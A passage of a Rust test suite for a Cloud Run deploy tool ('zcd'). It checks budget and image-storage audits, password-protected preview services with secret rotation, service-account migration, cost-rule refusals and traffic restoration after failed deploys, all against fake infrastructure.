    // The audit of a person's deploy (not CI, which cannot read budgets).
    let findings = block_on(audit.audit(&project_id(), "blog", false)).expect("audited");
    let raised: Vec<_> = findings
        .iter()
        .filter(|finding| finding.rule == "budget-raised")
        .collect();
    assert_eq!(raised.len(), 1, "{findings:?}");
    assert_eq!(
        raised[0].severity,
        AuditSeverity::Warning,
        "a note, never a refusal"
    );
    assert!(
        raised[0].message.contains(&format!(
            "the budget is 3 EUR instead of 1 (raised at unknown): the kill switch acts only at \
             the higher thresholds, and it stays raised until you run `zcd init --project {}`, \
             which returns it to 1",
            project_id()
        )),
        "{}",
        raised[0].message
    );
}

#[test]
fn the_embedded_audit_counts_only_the_deployed_package_after_its_prune() {
    let world = World::new();
    audited_killswitch(&world, Ingress::Internal);
    // Mid-deploy elsewhere: the preview's package holds one version more until its deploy
    // prunes it; another app's package has one more for good.
    push_versions(&world, "blog-preview", 3);
    push_versions(&world, "shop", 3);
    let only = AuditOnly::default();
    let audit = rules_audit(&world, &only);
    let ports = DeployPorts {
        audit: &audit,
        ..world.ports()
    };
    let report = deployed(run_deploy(
        &world,
        ports,
        &request(Caller::Ci, Trigger::Push),
        T0,
    ));
    for package in ["blog-preview", "shop"] {
        let note = format!(
            "audit warning: images: europe-west1-docker.pkg.dev/zcd-home-4f2a1c/zcd-apps/\
             {package}: 3 image versions stored; zcd keeps 2 (storage beyond the free 0.5 GB is \
             billed) (does not stop the deploy of blog; `zcd audit` shows the fix)"
        );
        assert!(report.notes.contains(&note), "{note}\n{:?}", report.notes);
    }
    assert_eq!(world.traffic_switches(), 1);
    assert_eq!(world.blog_images().len(), 2);

    // The deployed package itself is measured after this deploy's prune: when the prune cannot
    // delete the oldest version, three stay and the deploy stops before any traffic moves.
    world.ar.fail_next(
        |call| matches!(call, ArCall::DeleteImage { package, .. } if package == "blog"),
        PortError::Unavailable {
            message: "Artifact Registry is unavailable".into(),
        },
    );
    let err = failed(run_deploy(
        &world,
        ports,
        &request(Caller::Ci, Trigger::Push),
        T0 + 60,
    ));
    let DeployError::Audit { errors } = &err else {
        panic!("expected an audit refusal, got {err:?}");
    };
    assert_eq!(errors.len(), 1, "{errors:?}");
    assert!(
        errors[0].starts_with(
            "images: europe-west1-docker.pkg.dev/zcd-home-4f2a1c/zcd-apps/blog: 3 image versions"
        ),
        "{errors:?}"
    );
    assert_eq!(world.blog_images().len(), 3);
    assert_eq!(world.traffic_switches(), 1, "no traffic moved");
}

// ---------------------------------------------------------------------------------------------
// Preview
// ---------------------------------------------------------------------------------------------

const PREVIEW_URL: &str = "https://blog-preview-fake.europe-west1.run.app/blog/";
const PREVIEW_TAG_URL: &str = "https://zcd-cand---blog-preview-fake.europe-west1.run.app/blog/";

fn preview_manifest() -> Manifest {
    Manifest::from_toml_str(&format!(
        "{MANIFEST}\n[preview]\nbranch = \"main\"\nargs = {{ SITE = \"preview\" }}\n"
    ))
    .expect("manifest")
}

fn preview_request(caller: Caller) -> DeployRequest {
    DeployRequest {
        manifest: preview_manifest(),
        variant: Variant::Preview,
        ..request(caller, Trigger::Push)
    }
}

fn preview_name() -> ServiceName {
    ServiceName {
        service: "blog-preview".into(),
        ..app_name()
    }
}

/// The overlay answers 401 without the password and 200 with it.
fn lock_preview_urls(world: &World) {
    for url in [PREVIEW_URL, PREVIEW_TAG_URL] {
        world.probe.set_response(url, http_response(401, &[]));
        world
            .probe
            .set_authenticated_response(url, http_response(200, &[]));
    }
}

/// Images of `blog-preview` in `zcd-apps-preview`.
fn preview_images(world: &World) -> Vec<DockerImage> {
    world
        .ar
        .images(&preview_repository())
        .into_iter()
        .filter(|image| image.package == "blog-preview")
        .collect()
}

fn secret_writes(world: &World) -> Vec<SecretsCall> {
    world
        .secrets
        .calls()
        .into_iter()
        .filter(|call| {
            !matches!(
                call,
                SecretsCall::GetSecret(_) | SecretsCall::ListVersions(_)
            )
        })
        .collect()
}

#[test]
fn a_preview_is_planned_then_built_with_its_overlay_secret_and_password() {
    let world = World::new();
    lock_preview_urls(&world);
    let outcome =
        run_deploy(&world, world.ports(), &preview_request(Caller::Human), T0).expect("planned");
    let DeployOutcome::Planned { spec, stored } = outcome else {
        panic!("expected a plan, got {outcome:?}");
    };
    assert_eq!(spec.variants, [Variant::Preview]);
    let steps = spec.steps().join("\n");
    assert!(steps.contains("preview overlay"), "{steps}");
    assert!(steps.contains("in a file only you can read"), "{steps}");
    assert_eq!(world.mutations(), Vec::<String>::new());
    assert!(
        secret_writes(&world).is_empty(),
        "planning writes no secret"
    );

    let reports = block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &stored.id,
        None,
        at(T0 + 30),
    ))
    .expect("applied");
    let [report] = reports.as_slice() else {
        panic!("one service: {reports:?}");
    };
    assert_eq!(report.service, preview_name());
    // The password is returned once; `Debug` never shows it.
    let password = report.password.as_ref().expect("a new password");
    assert_eq!(password.expose(), FakePasswords::password(1).as_bytes());
    assert!(!format!("{report:?}").contains("fixed-password"));

    // Builds: the app image with the preview arguments, then the overlay on it by digest.
    let builds = world.builder.calls();
    let ImageBuilderCall::BuildApp(app) = &builds[0] else {
        panic!("app build first: {builds:?}");
    };
    assert_eq!(app.image.package, "blog-preview");
    assert_eq!(app.image.tag, "r1794045630-app");
    assert_eq!(
        app.build_args.get("SITE").map(String::as_str),
        Some("preview")
    );
    assert!(app.build_args.contains_key("ZCD_BUILD_DATE"));
    let ImageBuilderCall::BuildAndPush { files, image, .. } = &builds[1] else {
        panic!("overlay build second: {builds:?}");
    };
    assert_eq!(
        files,
        &["Dockerfile", "zcd-preview.conf", "40-zcd-htpasswd.sh"]
    );
    assert_eq!(image.tag, "r1794045630");
    // The app image was only a build step: the prune keeps the overlay alone.
    let images = preview_images(&world);
    assert_eq!(images.len(), 1, "{images:#?}");
    assert_eq!(images[0].tags, ["r1794045630"]);

    // Secret: created with the app label, read by zcd-run-preview only, then (last, so that a
    // failure before it stores no password) only the htpasswd hash added.
    let writes = secret_writes(&world);
    assert!(matches!(
        &writes[0],
        SecretsCall::CreateSecret { name, labels: l }
            if name.secret == "zcd-blog-preview-htpasswd"
                && *l == labels(&[("zcd-project", "blog")])
    ));
    assert!(matches!(
        &writes[1],
        SecretsCall::GrantAccessor { member, .. }
            if member.0
                == "serviceAccount:zcd-run-preview@zcd-home-4f2a1c.iam.gserviceaccount.com"
    ));
    let SecretsCall::AddVersion { value, .. } = &writes[2] else {
        panic!("{writes:?}");
    };
    let stored_line = std::str::from_utf8(value.expose()).expect("utf-8");
    assert_eq!(
        stored_line,
        zcd_core::preview::htpasswd_line("preview", &FakePasswords::password(1), "saltsalt")
            .expect("line")
    );
    assert!(!stored_line.contains("fixed-password"));

    // Service: overlay port, the secret as env, labelled for the app, then public.
    let calls = world.run.calls();
    let Some(RunCall::CreateService { name, spec }) = calls
        .iter()
        .find(|call| matches!(call, RunCall::CreateService { .. }))
    else {
        panic!("no service created: {calls:?}");
    };
    assert_eq!(name, &preview_name());
    assert_eq!(
        spec.template.port, 8080,
        "the app keeps 80, the overlay listens on 8080"
    );
    assert_eq!(spec.template.env.len(), 1);
    assert_eq!(spec.template.env[0].name, "ZCD_PREVIEW_HTPASSWD");
    assert_eq!(spec.labels, labels(&[("zcd-project", "blog")]));
    assert!(calls.iter().any(|call| matches!(call,
        RunCall::AddIamBinding { name, member, .. } if *name == preview_name() && member.0 == "allUsers")));
    // Smoke: 401 without the password, 200 with it.
    let gets: Vec<bool> = world
        .probe
        .calls()
        .into_iter()
        .map(|HttpProbeCall::Get(request)| {
            assert_eq!(request.url, PREVIEW_URL);
            request.basic_auth.is_some()
        })
        .collect();
    assert_eq!(gets, [false, true]);
}

#[test]
fn a_preview_update_keeps_its_password_unless_asked_and_ci_never_touches_secrets() {
    let world = World::new();
    lock_preview_urls(&world);
    // Created once (plan + apply), as above.
    let DeployOutcome::Planned { stored, .. } =
        run_deploy(&world, world.ports(), &preview_request(Caller::Human), T0).expect("plan")
    else {
        panic!("expected a plan");
    };
    block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &stored.id,
        None,
        at(T0 + 30),
    ))
    .expect("created");
    world.secrets.clear_calls();
    world.probe.clear_calls();

    // A person's update: the password stays; the smoke test only checks the 401.
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &preview_request(Caller::Human),
        T0 + 60,
    ));
    assert_eq!(report.password, None);
    assert!(secret_writes(&world).is_empty());
    assert_eq!(world.passwords.drawn(), 1);
    assert!(
        world
            .probe
            .calls()
            .iter()
            .all(|HttpProbeCall::Get(request)| request.url == PREVIEW_TAG_URL
                && request.basic_auth.is_none())
    );

    // `--rotate-password`: a new password, the old version destroyed.
    let rotate = DeployRequest {
        rotate_password: true,
        ..preview_request(Caller::Human)
    };
    let report = deployed(run_deploy(&world, world.ports(), &rotate, T0 + 120));
    assert_eq!(
        report.password.as_ref().map(|p| p.expose().to_vec()),
        Some(FakePasswords::password(2).into_bytes())
    );
    assert!(
        report
            .notes
            .iter()
            .any(|note| note.contains("1 older version(s) destroyed")),
        "{:?}",
        report.notes
    );
    assert!(
        secret_writes(&world)
            .iter()
            .any(|call| matches!(call, SecretsCall::DestroyVersion(_)))
    );

    // CI deploys the preview but never reads or writes Secret Manager.
    world.secrets.clear_calls();
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &preview_request(Caller::Ci),
        T0 + 180,
    ));
    assert_eq!(report.service, preview_name());
    assert!(world.secrets.calls().is_empty());
    assert!(preview_images(&world).len() <= 2);
}

#[test]
fn a_first_deploy_with_preview_creates_both_services_and_preview_needs_its_table() {
    let world = without_app(World::new());
    lock_preview_urls(&world);
    let first = DeployRequest {
        manifest: preview_manifest(),
        ..request(Caller::Human, Trigger::Manual)
    };
    let DeployOutcome::Planned { spec, stored } =
        run_deploy(&world, world.ports(), &first, T0).expect("plan")
    else {
        panic!("expected a plan");
    };
    assert_eq!(spec.variants, [Variant::Production, Variant::Preview]);
    let reports = block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &stored.id,
        None,
        at(T0 + 30),
    ))
    .expect("applied");
    let services: Vec<&str> = reports.iter().map(|r| r.service.service.as_str()).collect();
    assert_eq!(services, ["blog", "blog-preview"]);
    assert_eq!(reports[0].password, None);
    assert!(reports[1].password.is_some());

    // `--preview` without a [preview] table is refused before anything is read twice.
    let world = World::new();
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &DeployRequest {
            variant: Variant::Preview,
            ..request(Caller::Human, Trigger::Manual)
        },
        T0,
    ));
    assert!(matches!(err, DeployError::NoPreview), "{err:?}");
    assert_eq!(world.mutations(), Vec::<String>::new());
}

/// The preview secret of `blog`.
fn preview_secret() -> SecretName {
    SecretName {
        project: project_id(),
        secret: "zcd-blog-preview-htpasswd".into(),
    }
}

fn member(account_id: &str) -> Principal {
    Principal(format!(
        "serviceAccount:{account_id}@zcd-home-4f2a1c.iam.gserviceaccount.com"
    ))
}

/// A preview as an older zcd left it: public, running as `zcd-run` an image of `zcd-apps`, its
/// password secret readable by `zcd-run` only, nothing in `zcd-apps-preview`.
fn old_preview(world: &World) {
    let image =
        format!("{REGION}-docker.pkg.dev/zcd-home-4f2a1c/zcd-apps/blog-preview@{OLD_DIGEST}");
    block_on(world.run.create_service(
        &preview_name(),
        &NewService {
            template: RevisionTemplate {
                revision: Some("blog-preview-r1".into()),
                ..template_with(image, 0, 2, "zcd-run")
            },
            ingress: Ingress::All,
            labels: labels(&[("zcd-project", "blog")]),
        },
    ))
    .expect("old preview");
    make_public(&world.run, &preview_name());
    for (digest, tag) in [(OLD_DIGEST, "r1"), ("sha256:0b", "r0")] {
        world.ar.push_image(
            &repository(),
            DockerImage {
                package: "blog-preview".into(),
                digest: digest.into(),
                tags: vec![tag.into()],
                size_bytes: 40_000_000,
                uploaded_at: UNIX_EPOCH,
            },
        );
    }
    world.secrets.insert_secret(
        &preview_secret(),
        labels(&[("zcd-project", "blog")]),
        Default::default(),
        Some(SecretValue::new("preview:$5$old")),
    );
    block_on(
        world
            .secrets
            .grant_accessor(&preview_secret(), &member("zcd-run")),
    )
    .expect("old reader");
    world.secrets.clear_calls();
    world.run.clear_calls();
    world.ar.clear_calls();
}

#[test]
fn a_preview_runs_as_its_own_account_from_its_own_repository() {
    let world = World::new();
    lock_preview_urls(&world);
    let (spec, id) = planned(run_deploy(
        &world,
        world.ports(),
        &preview_request(Caller::Human),
        T0,
    ));
    let steps = spec.steps().join("\n");
    assert!(
        steps.contains(
            "push it to europe-west1-docker.pkg.dev/zcd-home-4f2a1c/zcd-apps-preview/blog-preview"
        ),
        "{steps}"
    );
    assert!(
        steps.contains("service account zcd-run-preview@zcd-home-4f2a1c.iam.gserviceaccount.com"),
        "{steps}"
    );
    assert!(steps.contains("let zcd-run-preview@"), "{steps}");
    block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &id,
        None,
        at(T0 + 30),
    ))
    .expect("applied");
    let template = world.run.template(&preview_name()).expect("template");
    assert_eq!(
        template.service_account,
        "zcd-run-preview@zcd-home-4f2a1c.iam.gserviceaccount.com"
    );
    assert!(
        template.image.starts_with(
            "europe-west1-docker.pkg.dev/zcd-home-4f2a1c/zcd-apps-preview/blog-preview@"
        ),
        "{}",
        template.image
    );
    assert_eq!(
        world.secrets.accessors(&preview_secret()),
        [member("zcd-run-preview")]
    );
    // Production's repository is not touched: its one image stays, no preview image lands there.
    assert_eq!(world.blog_images().len(), 1);
    assert!(
        world
            .ar
            .images(&repository())
            .iter()
            .all(|image| image.package == "blog")
    );
    assert!(!world.ar.calls().iter().any(|call| matches!(call,
        ArCall::DeleteImage { name, .. } | ArCall::DeletePackage { name, .. } if *name == repository())));

    // Production keeps running as zcd-run from zcd-apps.
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0 + 60,
    ));
    assert!(report.image.contains("/zcd-apps/blog@"), "{}", report.image);
    assert_eq!(
        world
            .run
            .template(&app_name())
            .expect("template")
            .service_account,
        "zcd-run@zcd-home-4f2a1c.iam.gserviceaccount.com"
    );
}

#[test]
fn a_person_moves_a_preview_an_older_zcd_deployed() {
    let world = World::new();
    lock_preview_urls(&world);
    old_preview(&world);
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &preview_request(Caller::Human),
        T0 + 60,
    ));
    let notes = report.notes.join("\n");
    assert!(
        notes.contains(
            "preview blog-preview ran as zcd-run@zcd-home-4f2a1c.iam.gserviceaccount.com from an \
             image in zcd-apps: this deploy moves it to \
             zcd-run-preview@zcd-home-4f2a1c.iam.gserviceaccount.com and its images to \
             zcd-apps-preview"
        ),
        "{notes}"
    );
    assert!(notes.contains("secret zcd-blog-preview-htpasswd: zcd-run-preview may read it now"));
    assert!(notes.contains("secret zcd-blog-preview-htpasswd: zcd-run may no longer read it"));
    assert!(notes.contains("deleted the preview's old package blog-preview in zcd-apps"));
    assert_eq!(report.password, None, "the password stays");

    // zcd-run-preview could read the password before the new revision started.
    let secret_calls = world.secrets.calls();
    let granted = secret_calls
        .iter()
        .position(|call| matches!(call, SecretsCall::GrantAccessor { member: m, .. } if *m == member("zcd-run-preview")))
        .expect("granted");
    let revoked = secret_calls
        .iter()
        .position(|call| matches!(call, SecretsCall::SetSecretPolicy { .. }))
        .expect("revoked");
    assert!(granted < revoked);
    assert_eq!(
        world.secrets.accessors(&preview_secret()),
        [member("zcd-run-preview")]
    );
    let template = world.run.template(&preview_name()).expect("template");
    assert_eq!(
        template.service_account,
        "zcd-run-preview@zcd-home-4f2a1c.iam.gserviceaccount.com"
    );
    assert!(template.image.contains("/zcd-apps-preview/blog-preview@"));
    // The old package is gone, production's image stays.
    assert!(
        world
            .ar
            .images(&repository())
            .iter()
            .all(|image| image.package == "blog")
    );
    assert_eq!(world.blog_images().len(), 1);
    assert_eq!(preview_images(&world).len(), 1);

    // Moved: the next deploy is a plain update.
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &preview_request(Caller::Human),
        T0 + 120,
    ));
    assert!(
        !report.notes.iter().any(|note| note.contains("moves it")),
        "{:?}",
        report.notes
    );
    // And CI deploys it from now on, without Secret Manager.
    world.secrets.clear_calls();
    deployed(run_deploy(
        &world,
        world.ports(),
        &preview_request(Caller::Ci),
        T0 + 180,
    ));
    assert!(world.secrets.calls().is_empty());
}

#[test]
fn ci_refuses_a_preview_that_still_runs_as_zcd_run() {
    let world = World::new();
    lock_preview_urls(&world);
    old_preview(&world);
    world.builder.clear_calls();
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &preview_request(Caller::Ci),
        T0 + 60,
    ));
    assert!(
        matches!(err, DeployError::PreviewNotMoved { .. }),
        "{err:?}"
    );
    let text = err.to_string();
    assert!(
        text.contains("still runs as zcd-run@zcd-home-4f2a1c.iam.gserviceaccount.com"),
        "{text}"
    );
    assert!(
        text.contains("Run `zcd deploy --preview` once on your machine"),
        "{text}"
    );
    assert_eq!(world.mutations(), Vec::<String>::new());
    assert!(world.secrets.calls().is_empty());
}

#[test]
fn the_old_preview_package_stays_while_another_service_runs_it() {
    let world = World::new();
    lock_preview_urls(&world);
    old_preview(&world);
    block_on(world.run.create_service(
        &ServiceName {
            service: "mirror".into(),
            ..app_name()
        },
        &NewService {
            template: template_with(
                format!("{REGION}-docker.pkg.dev/zcd-home-4f2a1c/zcd-apps/blog-preview:r1"),
                0,
                2,
                "zcd-run",
            ),
            ingress: Ingress::Internal,
            labels: Labels::new(),
        },
    ))
    .expect("mirror");
    let report = deployed(run_deploy(
        &world,
        world.ports(),
        &preview_request(Caller::Human),
        T0 + 60,
    ));
    assert!(
        report.notes.contains(
            &"the preview's old package blog-preview in zcd-apps stays: service(s) mirror run \
              an image of it"
                .to_owned()
        ),
        "{:?}",
        report.notes
    );
    assert!(
        world
            .ar
            .images(&repository())
            .iter()
            .any(|image| image.package == "blog-preview")
    );
    // The secret moved all the same.
    assert_eq!(
        world.secrets.accessors(&preview_secret()),
        [member("zcd-run-preview")]
    );
}

#[test]
fn a_preview_needs_the_repository_of_zcd_init() {
    // A project an older `zcd init` made: zcd-apps only.
    let ar = std::sync::Arc::new(FakeAr::new());
    ar.push_image(
        &repository(),
        DockerImage {
            package: "blog".into(),
            digest: OLD_DIGEST.into(),
            tags: vec!["r1".into()],
            size_bytes: 40_000_000,
            uploaded_at: UNIX_EPOCH,
        },
    );
    let world = World {
        builder: FakeImageBuilder::pushing_to(ar.clone()),
        ar,
        ..World::new()
    };
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &preview_request(Caller::Human),
        T0,
    ));
    assert!(
        matches!(err, DeployError::PreviewSetupMissing { .. }),
        "{err:?}"
    );
    assert!(
        err.to_string()
            .contains("Run `zcd init --project zcd-home-4f2a1c` first")
    );
    assert_eq!(world.mutations(), Vec::<String>::new());
}

// ---------------------------------------------------------------------------------------------
// Review fixes
// ---------------------------------------------------------------------------------------------

fn planned(outcome: Result<DeployOutcome, DeployError>) -> (DeploySpec, PlanId) {
    match outcome {
        Ok(DeployOutcome::Planned { spec, stored }) => (*spec, stored.id),
        other => panic!("expected a plan, got {other:?}"),
    }
}

fn is_public(world: &World, name: &ServiceName) -> bool {
    world
        .run
        .iam_members(name, "roles/run.invoker")
        .contains(&Principal("allUsers".into()))
}

#[test]
fn a_first_deploy_that_stopped_after_creating_the_service_is_finished_by_the_next_plan() {
    let world = without_app(World::new());
    let (_, id) = planned(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    // The audit before the create passes; the one after it finds an error.
    world.audit.script(vec![
        Vec::new(),
        vec![finding(AuditSeverity::Error, "container-scanning-enabled")],
    ]);
    let err = block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &id,
        None,
        at(T0 + 30),
    ))
    .expect_err("audit error after the create");
    assert!(matches!(err, DeployError::Audit { .. }), "{err:?}");
    let left = world
        .run
        .service(&app_name())
        .expect("the service was created");
    assert_eq!(left.labels, labels(&[("zcd-project", "blog")]));
    assert!(!is_public(&world, &app_name()), "never made public");

    // CI cannot finish it (only a person grants allUsers), and changes nothing.
    world.run.clear_calls();
    world.builder.clear_calls();
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Ci, Trigger::Push),
        T0 + 60,
    ));
    assert!(matches!(err, DeployError::NotPublic { .. }), "{err:?}");
    assert!(err.to_string().contains("zcd apply"), "{err}");
    assert_eq!(world.mutations(), Vec::<String>::new());

    // A person's `zcd deploy` plans the rest of the first deploy instead of a doomed update.
    let (spec, id) = planned(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0 + 90,
    ));
    assert_eq!(world.mutations(), Vec::<String>::new());
    assert_eq!(spec.variants, [Variant::Production]);
    assert_eq!(spec.resume, [Variant::Production]);
    let steps = spec.steps().join("\n");
    assert!(
        steps.contains("exists (label zcd-project=blog) but is not public"),
        "{steps}"
    );
    assert!(
        steps.contains("grant roles/run.invoker to allUsers on blog"),
        "{steps}"
    );

    // `zcd apply` deploys a new revision with all traffic and makes the service public.
    let reports = block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &id,
        None,
        at(T0 + 120),
    ))
    .expect("finished");
    assert!(reports[0].created);
    assert!(is_public(&world, &app_name()));
    let calls = world.run.calls();
    assert!(
        !calls
            .iter()
            .any(|call| matches!(call, RunCall::CreateService { .. })),
        "{calls:#?}"
    );
    let Some(RunCall::UpdateTemplate {
        traffic, template, ..
    }) = calls
        .iter()
        .find(|call| matches!(call, RunCall::UpdateTemplate { .. }))
    else {
        panic!("no revision deployed: {calls:#?}");
    };
    assert_eq!(
        traffic,
        &[TrafficTarget {
            revision: TrafficRevision::Named(template.revision.clone().expect("named")),
            percent: 100,
            tag: None,
        }]
    );
    assert!(
        reports[0]
            .notes
            .iter()
            .any(|note| note.contains("existed without public access")),
        "{:?}",
        reports[0].notes
    );
    // Once public, the next deploy is a plain update again.
    deployed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0 + 180,
    ));
}

#[test]
fn the_first_deploy_audits_before_it_builds_or_creates_anything() {
    let world = without_app(World::new());
    let (_, id) = planned(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    world
        .audit
        .report(AuditSeverity::Error, "container-scanning-enabled");
    let err = block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &id,
        None,
        at(T0 + 30),
    ))
    .expect_err("audit error");
    assert!(matches!(err, DeployError::Audit { .. }), "{err:?}");
    assert_eq!(world.mutations(), Vec::<String>::new());
    assert!(world.smoke.calls().is_empty());
    assert_eq!(world.audit.calls.lock().expect("lock").len(), 1);
}

#[test]
fn an_unfinished_preview_is_finished_with_a_new_password() {
    let world = without_app(World::new());
    lock_preview_urls(&world);
    let first = DeployRequest {
        manifest: preview_manifest(),
        ..request(Caller::Human, Trigger::Manual)
    };
    let (spec, id) = planned(run_deploy(&world, world.ports(), &first, T0));
    assert_eq!(spec.variants, [Variant::Production, Variant::Preview]);
    // Production: audit before and after. Preview: audit before passes, after fails.
    world.audit.script(vec![
        Vec::new(),
        Vec::new(),
        Vec::new(),
        vec![finding(AuditSeverity::Error, "public-secret")],
    ]);
    let err = block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &id,
        None,
        at(T0 + 30),
    ))
    .expect_err("preview failed");
    assert!(
        matches!(err, DeployError::PreviewAfterCreate { .. }),
        "{err:?}"
    );
    // The error carries the password drawn for the preview for the CLI to hand over; neither
    // its message nor `Debug` shows it.
    let first_password = FakePasswords::password(1);
    assert!(
        matches!(&err, DeployError::PreviewAfterCreate { source, .. }
            if matches!(source.as_ref(), DeployError::PasswordDrawn { password, .. }
                if password.expose() == first_password.as_bytes())),
        "{err:?}"
    );
    assert!(!err.to_string().contains(&first_password), "{err}");
    assert!(!format!("{err:?}").contains(&first_password));
    assert!(is_public(&world, &app_name()));
    assert!(!is_public(&world, &preview_name()));

    // The production update notes the unfinished preview; `--preview` plans the rest.
    let report = deployed(run_deploy(&world, world.ports(), &first, T0 + 60));
    assert!(
        report
            .notes
            .iter()
            .any(|note| note.contains("blog-preview is not public")),
        "{:?}",
        report.notes
    );
    let (spec, id) = planned(run_deploy(
        &world,
        world.ports(),
        &preview_request(Caller::Human),
        T0 + 90,
    ));
    assert_eq!(spec.resume, [Variant::Preview]);
    let reports = block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &id,
        None,
        at(T0 + 120),
    ))
    .expect("finished");
    assert!(is_public(&world, &preview_name()));
    assert_eq!(
        reports[0].password.as_ref().map(|p| p.expose().to_vec()),
        Some(FakePasswords::password(2).into_bytes()),
        "a finished first deploy shows a new password"
    );
}

#[test]
fn money_rules_are_refused_before_anything_is_built() {
    let cases = [
        (
            "[run]\nport = 80\nmin_instances = 1\n",
            "min-instances is 1",
        ),
        (
            "[run]\nport = 80\nmax_instances = 3\n",
            "max-instances is 3",
        ),
        (
            "region = \"us-central1\"\n[run]\nport = 80\n",
            "not in the project region",
        ),
    ];
    for (extra, expected) in cases {
        let manifest = Manifest::from_toml_str(&format!(
            "schema = 1\nname = \"blog\"\nrecipe = \"static\"\nproject = \"zcd-home-4f2a1c\"\n{extra}"
        ))
        .expect("manifest");
        // An update and a first deploy alike.
        for world in [World::new(), without_app(World::new())] {
            let request = DeployRequest {
                manifest: manifest.clone(),
                ..request(Caller::Human, Trigger::Manual)
            };
            let err = failed(run_deploy(&world, world.ports(), &request, T0));
            assert!(matches!(err, DeployError::MoneyRules { .. }), "{err:?}");
            assert!(err.to_string().contains(expected), "{err}");
            assert!(err.to_string().contains("nothing was built"), "{err}");
            assert_eq!(world.mutations(), Vec::<String>::new());
            assert!(world.smoke.calls().is_empty());
            assert!(world.plans.is_empty());
        }
    }
}

#[test]
fn a_failed_rotation_shows_the_password_and_keeps_the_old_versions() {
    let world = World::new();
    lock_preview_urls(&world);
    let (_, id) = planned(run_deploy(
        &world,
        world.ports(),
        &preview_request(Caller::Human),
        T0,
    ));
    block_on(apply_deploy(
        world.ports(),
        &world.plans,
        &id,
        None,
        at(T0 + 30),
    ))
    .expect("created");
    world.secrets.clear_calls();
    // The final traffic switch fails (after the new version was added).
    world.run.fail_next(
        |call| {
            matches!(call, RunCall::SetTraffic { traffic, .. }
                if traffic.iter().any(|t| t.percent == 100
                    && t.revision == TrafficRevision::Named("blog-preview-r1794045720".into())))
        },
        PortError::Unavailable {
            message: "boom".into(),
        },
    );
    let rotate = DeployRequest {
        rotate_password: true,
        ..preview_request(Caller::Human)
    };
    let err = failed(run_deploy(&world, world.ports(), &rotate, T0 + 120));
    assert!(matches!(err, DeployError::PasswordDrawn { .. }), "{err:?}");
    let text = err.to_string();
    let new_password = FakePasswords::password(2);
    // The error carries the password for the CLI to hand over; its message never shows it.
    assert!(!text.contains(&new_password), "{text}");
    assert!(
        matches!(&err, DeployError::PasswordDrawn { password, .. }
            if password.expose() == new_password.as_bytes()),
        "{err:?}"
    );
    assert!(text.contains("user preview"), "{text}");
    assert!(text.contains("boom"), "{text}");
    assert!(
        !format!("{err:?}").contains(&new_password),
        "Debug redacts the password"
    );
    // The new version is there, the old one is not destroyed (the switch never happened).
    let writes = secret_writes(&world);
    assert!(
        writes
            .iter()
            .any(|call| matches!(call, SecretsCall::AddVersion { .. })),
        "{writes:?}"
    );
    assert!(
        !writes
            .iter()
            .any(|call| matches!(call, SecretsCall::DestroyVersion(_))),
        "{writes:?}"
    );

    // A rotation that goes through destroys the older versions, after the switch.
    world.secrets.clear_calls();
    let report = deployed(run_deploy(&world, world.ports(), &rotate, T0 + 180));
    assert_eq!(
        report.password.as_ref().map(|p| p.expose().to_vec()),
        Some(FakePasswords::password(3).into_bytes())
    );
    let destroyed = secret_writes(&world)
        .into_iter()
        .filter(|call| matches!(call, SecretsCall::DestroyVersion(_)))
        .count();
    assert_eq!(destroyed, 2, "both older versions");
    // A deploy that drew no password fails without one.
    let world = World::new();
    world.probe.set_response(TAG_URL, http_response(502, &[]));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::SmokeFailed { .. }), "{err:?}");
}

#[test]
fn a_failed_candidate_loses_its_tag_and_the_traffic_stays_put() {
    let world = World::new();
    world.probe.set_response(TAG_URL, http_response(502, &[]));
    let err = failed(run_deploy(
        &world,
        world.ports(),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::SmokeFailed { .. }), "{err:?}");
    assert_eq!(world.traffic_switches(), 0);
    assert_eq!(
        world.traffic_restores(),
        [vec![named_target("blog-r1", 100)]]
    );
    let service = world.run.service(&app_name()).expect("service");
    assert!(
        service
            .traffic
            .iter()
            .all(|status| status.target.tag.is_none()),
        "{:?}",
        service.traffic
    );
    assert!(
        !world
            .run
            .calls()
            .iter()
            .any(|call| matches!(call, RunCall::SetIngress { .. })),
        "traffic only, never ingress"
    );

    // A kill switch that closed the service meanwhile: the restore is traffic-only too.
    let world = World::new();
    let closing = AfterPatch {
        inner: &world.run,
        after_patch: Box::new(|run, _| run.simulate_ingress_change(&app_name(), Ingress::Internal)),
    };
    let err = failed(run_deploy(
        &world,
        world.ports_with(&closing, &world.probe),
        &request(Caller::Human, Trigger::Manual),
        T0,
    ));
    assert!(matches!(err, DeployError::Closed { .. }), "{err:?}");
    assert_eq!(
        world.traffic_restores(),
        [vec![named_target("blog-r1", 100)]]
    );
    assert_eq!(
        world.run.service(&app_name()).expect("service").ingress,
        Ingress::Internal
    );

    // A restore that fails is reported with the original error.
    let world = World::new();
    world.probe.set_response(TAG_URL, http_response(502, &[]));
    world.run.fail_next(
        |call| matches!(call, RunCall::SetTraffic { .. }),
        PortError::Unavailable {
            message: "restore down".into(),
        },
    );
